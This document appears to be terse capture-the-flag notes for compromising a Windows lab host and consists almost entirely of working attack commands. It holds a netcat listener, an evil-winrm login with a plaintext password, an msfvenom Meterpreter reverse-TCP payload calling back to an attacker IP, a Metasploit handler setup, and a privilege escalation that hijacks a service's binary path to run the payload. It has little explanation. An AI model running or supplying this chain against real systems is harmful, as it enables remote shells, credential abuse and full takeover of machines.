
sudo nc -lvnp 389
evil-winrm -i 10.10.10.233 -u svc-printer -p '1edFg43012!!'


└─$ msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.11 LPORT=1337 -f exe > shellx86.exe
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp set LHOST YOUR_IP set LPORT 1337

upload shellx86.exe

*Evil-WinRM* PS C:\Users\svc-printer\Documents> sc.exe config VMTools binPath="C:\Users\svc-printer\Documents\shellx86.exe"
(keep trying different tools until you succeed)
sc.exe start VMTools